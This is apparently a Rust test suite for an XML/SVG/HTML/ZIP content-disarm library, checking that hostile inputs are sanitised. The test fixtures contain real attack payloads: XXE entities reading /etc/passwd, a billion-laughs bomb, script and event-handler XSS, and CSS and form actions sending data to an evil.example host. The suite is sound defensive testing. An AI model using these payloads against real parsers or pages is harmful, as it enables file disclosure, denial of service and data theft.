// SPDX-License-Identifier: MIT OR Apache-2.0

use sorane_xml::{
    DisarmOptions, DisarmProfile, ProcessDocumentOptions, audit_xml_security,
    disarm_document_json_string, disarm_local_document_json_string, disarm_svg, disarm_xml,
    process_document, process_document_json_string, sha256_hex,
};

#[cfg(feature = "xslt")]
use sorane_xml::{STRICT_SANDBOX_CSP, SandboxOptions, sanitize_form_html};

#[cfg(feature = "zip")]
use sorane_xml::{DisarmActionKind, audit_zip_security, disarm_zip, zip::ZipArchive};

#[cfg(all(feature = "xslt", feature = "zip"))]
use sorane_xml::preview_local_document_json_string;

/// Helper to build an uncompressed (STORE) ZIP archive for tests without external crates.
#[cfg(feature = "zip")]
fn build_test_zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
    fn crc32(data: &[u8]) -> u32 {
        let mut crc = 0xffff_ffffu32;
        for &byte in data {
            crc ^= byte as u32;
            for _ in 0..8 {
                let mask = (crc & 1).wrapping_neg();
                crc = (crc >> 1) ^ (0xedb8_8320 & mask);
            }
        }
        !crc
    }

    let mut out = Vec::new();
    let mut central = Vec::new();
    for (name, body) in entries {
        let name_bytes = name.as_bytes();
        let offset = out.len() as u32;
        let checksum = crc32(body);
        let len = body.len() as u32;

        // Local file header
        out.extend_from_slice(&0x0403_4b50u32.to_le_bytes());
        out.extend_from_slice(&20u16.to_le_bytes());
        out.extend_from_slice(&0x0800u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&checksum.to_le_bytes());
        out.extend_from_slice(&len.to_le_bytes());
        out.extend_from_slice(&len.to_le_bytes());
        out.extend_from_slice(&(name_bytes.len() as u16).to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(name_bytes);
        out.extend_from_slice(body);

        // Central directory header
        central.extend_from_slice(&0x0201_4b50u32.to_le_bytes());
        central.extend_from_slice(&20u16.to_le_bytes());
        central.extend_from_slice(&20u16.to_le_bytes());
        central.extend_from_slice(&0x0800u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&checksum.to_le_bytes());
        central.extend_from_slice(&len.to_le_bytes());
        central.extend_from_slice(&len.to_le_bytes());
        central.extend_from_slice(&(name_bytes.len() as u16).to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u32.to_le_bytes());
        central.extend_from_slice(&offset.to_le_bytes());
        central.extend_from_slice(name_bytes);
    }

    let cd_offset = out.len() as u32;
    let cd_size = central.len() as u32;
    out.extend_from_slice(&central);

    // End of central directory
    out.extend_from_slice(&0x0605_4b50u32.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    out.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    out.extend_from_slice(&cd_size.to_le_bytes());
    out.extend_from_slice(&cd_offset.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out
}

#[test]
fn disarm_xml_strips_active_constructs_and_satisfies_cdr_invariant() {
    let hostile = br#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE Notice SYSTEM "https://evil.example/dtd.dtd">
<?xml-stylesheet type="text/xsl" href="https://evil.example/steal.xsl"?>
<!-- sensitive internal comment -->
<Notice xmlns:xi="http://www.w3.org/2001/XInclude"
        xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
        xsi:schemaLocation="urn:demo https://evil.example/schema.xsd"
        xml:base="https://evil.example/base/">
  <xi:include href="file:///etc/passwd" parse="text"/>
  <Title>Clean Title</Title>
  <Amount>42000</Amount>
</Notice>"#;

    let disarmed = disarm_xml(hostile, &DisarmOptions::strict()).expect("disarm should succeed");
    assert!(disarmed.report.output_safe);
    assert_eq!(disarmed.report.input_sha256, sha256_hex(hostile));
    assert_eq!(
        disarmed.report.output_sha256,
        sha256_hex(disarmed.xml.as_bytes())
    );
    assert!(!disarmed.xml.contains("DOCTYPE"));
    assert!(!disarmed.xml.contains("xml-stylesheet"));
    assert!(!disarmed.xml.contains("sensitive internal comment"));
    assert!(!disarmed.xml.contains("etc/passwd"));
    assert!(!disarmed.xml.contains("schemaLocation"));
    assert!(!disarmed.xml.contains("xml:base"));
    assert!(disarmed.xml.contains("<Title>Clean Title</Title>"));
    assert!(disarmed.xml.contains("<Amount>42000</Amount>"));

    // CDR Safety Invariant: re-auditing output must report safe with zero findings.
    let reaudit = audit_xml_security(disarmed.xml.as_bytes());
    assert!(reaudit.safe, "re-audit findings: {:?}", reaudit.findings);
    assert!(
        reaudit.findings.is_empty(),
        "expected 0 findings after CDR, got {:?}",
        reaudit.findings
    );

    // Idempotency: disarming a disarmed document produces identical SHA-256.
    let second = disarm_xml(disarmed.xml.as_bytes(), &DisarmOptions::strict())
        .expect("second disarm should succeed");
    assert_eq!(second.report.output_sha256, disarmed.report.output_sha256);

    // SARIF 2.1.0 output parses cleanly and references sorane-xml-cdr.
    let sarif: serde_json::Value =
        serde_json::from_str(&disarmed.report.to_sarif_json()).expect("valid SARIF JSON");
    assert_eq!(sarif["version"], "2.1.0");
    assert_eq!(sarif["runs"][0]["tool"]["driver"]["name"], "sorane-xml-cdr");
    assert!(!sarif["runs"][0]["results"].as_array().unwrap().is_empty());
}

#[test]
fn disarm_xml_rejects_internal_dtd_xxe_and_utf7() {
    let xxe = br#"<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>"#;
    assert!(disarm_xml(xxe, &DisarmOptions::default()).is_err());

    let billion_laughs = br#"<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;">
]>
<lolz>&lol2;</lolz>"#;
    assert!(disarm_xml(billion_laughs, &DisarmOptions::default()).is_err());

    let utf7 = b"+ADw-Notice+AD4-test+ADw-/Notice+AD4-";
    assert!(disarm_xml(utf7, &DisarmOptions::default()).is_err());
}

#[test]
fn disarm_xml_profile_controls_safe_local_stylesheet_and_marks_signature_invalidation() {
    let signed = br#"<?xml version="1.0" encoding="UTF-8"?>
<?xml-stylesheet type="text/xsl" href="style/notice.xsl"?>
<Document xmlns:ds="http://www.w3.org/2000/09/xmldsig#">
  <Body>Value</Body>
  <ds:Signature><ds:SignedInfo/></ds:Signature>
</Document>"#;

    let gov = disarm_xml(signed, &DisarmOptions::gov_document()).expect("gov profile");
    assert!(
        gov.xml
            .contains(r#"<?xml-stylesheet type="text/xsl" href="style/notice.xsl"?>"#)
    );
    assert!(gov.report.signature_present);
    assert!(gov.report.signature_invalidated);
    assert!(gov.report.output_safe);

    let strict = disarm_xml(signed, &DisarmOptions::strict()).expect("strict profile");
    assert!(!strict.xml.contains("xml-stylesheet"));
    assert!(strict.report.signature_present);
    assert!(strict.report.signature_invalidated);
    assert!(strict.report.output_safe);
}

#[test]
fn disarm_xml_strips_dangerous_xslt_extensions_and_external_document_calls() {
    let xsl = br#"<?xml version="1.0" encoding="UTF-8"?>
<xsl:stylesheet version="1.0"
    xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
    xmlns:msxsl="urn:schemas-microsoft-com:xslt">
  <msxsl:script language="JScript" implements-prefix="user">alert(1)</msxsl:script>
  <xsl:template match="/">
    <xsl:value-of select="document('https://evil.example/secret')"/>
    <div><xsl:value-of select="root/title"/></div>
  </xsl:template>
</xsl:stylesheet>"#;

    let disarmed = disarm_xml(xsl, &DisarmOptions::strict()).expect("disarm XSL");
    assert!(!disarmed.xml.contains("msxsl:script"));
    assert!(!disarmed.xml.contains("https://evil.example/secret"));
    assert!(disarmed.xml.contains("root/title"));
    assert!(disarmed.report.output_safe);
    let reaudit = audit_xml_security(disarmed.xml.as_bytes());
    assert!(reaudit.safe, "re-audit findings: {:?}", reaudit.findings);
    assert!(reaudit.findings.is_empty());
}

#[test]
fn disarm_svg_strips_scripts_event_handlers_and_external_uris_while_keeping_vectors() {
    let hostile_svg = br##"<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 100 100" onload="alert(1)">
  <style>@import url("https://evil.example/a.css"); .ok { fill: #0017c1; } .bad { background: url(https://evil.example/p.png); }</style>
  <script>alert('xss')</script>
  <foreignObject width="50" height="50"><div xmlns="http://www.w3.org/1999/xhtml">html</div></foreignObject>
  <defs><path id="shape1" d="M0 0 L10 10"/></defs>
  <use xlink:href="#shape1" onclick="evil()"/>
  <use href="https://evil.example/ext.svg#p"/>
  <image href="https://evil.example/track.png" width="10" height="10"/>
  <a href="javascript:alert(1)"><text x="10" y="20">Safe Label</text></a>
  <rect x="5" y="5" width="40" height="20" class="ok"/>
</svg>"##;

    let disarmed = disarm_svg(hostile_svg, &DisarmOptions::strict()).expect("disarm SVG");
    assert!(disarmed.report.output_safe);
    assert!(!disarmed.xml.contains("<script"));
    assert!(!disarmed.xml.contains("foreignObject"));
    assert!(!disarmed.xml.contains("onload"));
    assert!(!disarmed.xml.contains("onclick"));
    assert!(!disarmed.xml.contains("javascript:"));
    assert!(!disarmed.xml.contains("https://evil.example"));
    assert!(!disarmed.xml.contains("@import"));
    assert!(
        disarmed.xml.contains(r##"href="#shape1""##)
            || disarmed.xml.contains(r##"xlink:href="#shape1""##)
    );
    assert!(disarmed.xml.contains("<rect"));
    assert!(disarmed.xml.contains("d=\"M0 0 L10 10\""));

    let reaudit = audit_xml_security(disarmed.xml.as_bytes());
    assert!(reaudit.safe);
    assert!(reaudit.findings.is_empty());

    // Idempotent second pass
    let second = disarm_svg(disarmed.xml.as_bytes(), &DisarmOptions::strict()).expect("2nd svg");
    assert_eq!(second.report.output_sha256, disarmed.report.output_sha256);
}

#[cfg(feature = "zip")]
#[test]
fn disarm_zip_filters_extensions_disarms_members_and_controls_nested_zips() {
    let inner_xml = br#"<?xml version="1.0"?>
<!DOCTYPE Doc SYSTEM "https://evil.example/x.dtd">
<Doc><Name>Nested Value</Name></Doc>"#;
    let nested_zip = build_test_zip(&[("inner.xml", inner_xml), ("bad.exe", b"MZ")]);
    let outer_svg = br#"<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script><rect width="10" height="10"/></svg>"#;
    let outer_zip = build_test_zip(&[
        ("notice.xml", inner_xml),
        ("diagram.svg", outer_svg),
        ("malware.exe", b"MZ\x90\x00"),
        ("payload.js", b"alert(1)"),
        ("nested.zip", &nested_zip),
    ]);

    // Strict profile: drops .exe, .js, AND nested.zip; disarms notice.xml and diagram.svg.
    let strict = disarm_zip(&outer_zip, &DisarmOptions::strict()).expect("strict zip disarm");
    assert!(strict.report.output_safe);
    assert!(strict.retained_entries.contains(&"notice.xml".to_owned()));
    assert!(strict.retained_entries.contains(&"diagram.svg".to_owned()));
    assert!(!strict.retained_entries.iter().any(|n| n.ends_with(".exe")));
    assert!(!strict.retained_entries.iter().any(|n| n.ends_with(".js")));
    assert!(!strict.retained_entries.iter().any(|n| n.ends_with(".zip")));
    assert!(
        strict
            .report
            .actions
            .iter()
            .any(|a| a.kind == DisarmActionKind::Blocked && a.rule_id == "CDR-ZIP-NESTED")
    );
    let strict_reaudit = audit_zip_security(&strict.bytes);
    assert!(
        strict_reaudit.safe,
        "strict zip re-audit findings: {:?}",
        strict_reaudit.findings
    );
    assert!(strict_reaudit.findings.is_empty());

    // Verify clean archive is readable by ZipArchive and disarmed XML/SVG inside are clean.
    let opened = ZipArchive::open(&strict.bytes).expect("repacked ZIP opens cleanly");
    let clean_xml = opened
        .read_entry("notice.xml")
        .expect("notice.xml")
        .expect("notice.xml present");
    assert!(!String::from_utf8_lossy(&clean_xml).contains("DOCTYPE"));
    let clean_svg = opened
        .read_entry("diagram.svg")
        .expect("diagram.svg")
        .expect("diagram.svg present");
    assert!(!String::from_utf8_lossy(&clean_svg).contains("<script"));

    // GovDocument profile: allows 1-level nested ZIP and disarms its members too.
    let gov = disarm_zip(&outer_zip, &DisarmOptions::gov_document()).expect("gov zip disarm");
    assert!(gov.report.output_safe);
    assert!(gov.retained_entries.contains(&"nested.zip".to_owned()));
    let gov_opened = ZipArchive::open(&gov.bytes).expect("gov repacked ZIP");
    let clean_nested_bytes = gov_opened
        .read_entry("nested.zip")
        .expect("nested.zip")
        .expect("nested.zip present");
    let nested_opened = ZipArchive::open(&clean_nested_bytes).expect("inner repacked ZIP");
    assert!(
        nested_opened
            .read_entry("inner.xml")
            .expect("read inner.xml")
            .is_some()
    );
    assert!(
        nested_opened
            .read_entry("bad.exe")
            .expect("read bad.exe")
            .is_none()
    );
    let gov_reaudit = audit_zip_security(&gov.bytes);
    assert!(gov_reaudit.safe);
    assert!(gov_reaudit.findings.is_empty());
}

#[cfg(feature = "xslt")]
#[test]
fn sandbox_hardening_blocks_mxss_css_escapes_form_actions_and_injects_csp() {
    let hostile_html = r#"<html><head><style>
      .a { background: \75\72\6c(https://evil.example/leak.png); }
      .b { background-image: image-set(url("https://evil.example/hi.png") 2x); }
      .c { content: "</style><script>alert(1)</script>"; }
    </style></head>
    <body>
      <noscript><img src="x" onerror="alert(1)"></noscript>
      <template><script>alert(2)</script></template>
      <foreignObject><iframe src="https://evil.example"></iframe></foreignObject>
      <math><mtext><script>alert(3)</script></mtext></math>
      <form action="https://evil.example/steal" method="post">
        <button formaction="javascript:alert(4)">Send</button>
      </form>
      <p>Safe text content</p>
    </body></html>"#;

    let sanitized = sanitize_form_html(hostile_html, &SandboxOptions::strict());
    assert!(sanitized.html.contains(STRICT_SANDBOX_CSP));
    assert!(!sanitized.html.contains("<noscript"));
    assert!(!sanitized.html.contains("<template"));
    assert!(!sanitized.html.contains("foreignObject"));
    assert!(!sanitized.html.contains("<math"));
    assert!(!sanitized.html.contains("<script"));
    assert!(!sanitized.html.contains("https://evil.example/leak.png"));
    assert!(!sanitized.html.contains("https://evil.example/hi.png"));
    assert!(!sanitized.html.contains("https://evil.example/steal"));
    assert!(!sanitized.html.contains("javascript:alert"));
    assert!(sanitized.html.contains("Safe text content"));
}

#[test]
fn process_document_pipeline_handles_clean_and_hostile_inputs_uniformly() {
    let xml = br#"<?xml version="1.0" encoding="UTF-8"?>
<Application>
  <Applicant>Taro Sorane</Applicant>
  <Amount>50000</Amount>
</Application>"#;

    let processed = process_document(xml, &ProcessDocumentOptions::strict_cdr());
    assert_eq!(processed.kind, "xml");
    assert_eq!(processed.sha256, sha256_hex(xml));
    assert!(processed.security_audit.safe);
    assert!(processed.document.is_some());
    assert!(
        processed
            .markdown
            .as_deref()
            .is_some_and(|md| md.contains("Taro Sorane"))
    );
    assert!(
        processed
            .disarm_report
            .as_ref()
            .is_some_and(|r| r.output_safe && r.profile == DisarmProfile::Strict)
    );
    assert!(processed.disarm_output_base64.is_some());
    assert_eq!(
        processed.disarm_output_mime.as_deref(),
        Some("application/xml")
    );
    assert_eq!(processed.disarm_output_extension.as_deref(), Some("xml"));
    assert!(processed.sarif_json.is_some());

    // JSON helper round-trip
    let json_str =
        process_document_json_string(xml, Some(r#"{"profile":"ai_ingest","include_html":true}"#))
            .expect("process_document_json_string");
    let parsed: serde_json::Value = serde_json::from_str(&json_str).expect("valid JSON");
    assert_eq!(parsed["kind"], "xml");
    assert_eq!(parsed["disarm_report"]["profile"], "ai_ingest");
    assert!(parsed["sanitized_html"].as_str().is_some());

    // Disarm JSON helper round-trip
    let disarm_str = disarm_document_json_string(xml, Some(r#"{"profile":"strict"}"#))
        .expect("disarm_document_json_string");
    let disarm_val: serde_json::Value = serde_json::from_str(&disarm_str).expect("valid JSON");
    assert_eq!(disarm_val["kind"], "xml");
    assert_eq!(disarm_val["report"]["output_safe"], true);
    assert!(disarm_val["output_base64"].as_str().is_some());

    // Local viewer disarm JSON helper
    let local_disarm = disarm_local_document_json_string(xml, "xml", "gov_document")
        .expect("disarm_local_document_json_string");
    let local_val: serde_json::Value = serde_json::from_str(&local_disarm).expect("valid JSON");
    assert_eq!(local_val["extension"], "xml");
    assert_eq!(local_val["report"]["output_safe"], true);

    // Hostile XXE: pipeline returns audit findings and captures errors without panicking.
    let xxe =
        br#"<?xml version="1.0"?><!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]><a>&x;</a>"#;
    let hostile_res = process_document(xxe, &ProcessDocumentOptions::strict_cdr());
    assert!(!hostile_res.security_audit.safe);
    assert!(hostile_res.disarm_error.is_some());
    assert!(hostile_res.inspect_error.is_some());
}

#[cfg(all(feature = "xslt", feature = "zip"))]
#[test]
fn preview_local_document_json_enriches_output_with_sha256_audit_markdown_and_summary() {
    let xml = br#"<?xml version="1.0" encoding="UTF-8"?>
<Notice><Title>Official Notice</Title><Number>2026-001</Number></Notice>"#;
    let preview_str =
        preview_local_document_json_string(xml, "xml").expect("preview_local_document_json_string");
    let preview: serde_json::Value = serde_json::from_str(&preview_str).expect("valid JSON");
    assert_eq!(preview["sha256"], sha256_hex(xml));
    assert_eq!(preview["security_audit"]["safe"], true);
    let doc0 = &preview["documents"][0];
    assert_eq!(doc0["structured"], true);
    assert!(
        doc0["html"]
            .as_str()
            .is_some_and(|h| h.contains("Official Notice"))
    );
    assert!(
        doc0["markdown"]
            .as_str()
            .is_some_and(|m| m.contains("Official Notice"))
    );
    assert!(doc0["summary"]["fields"].is_array());
}
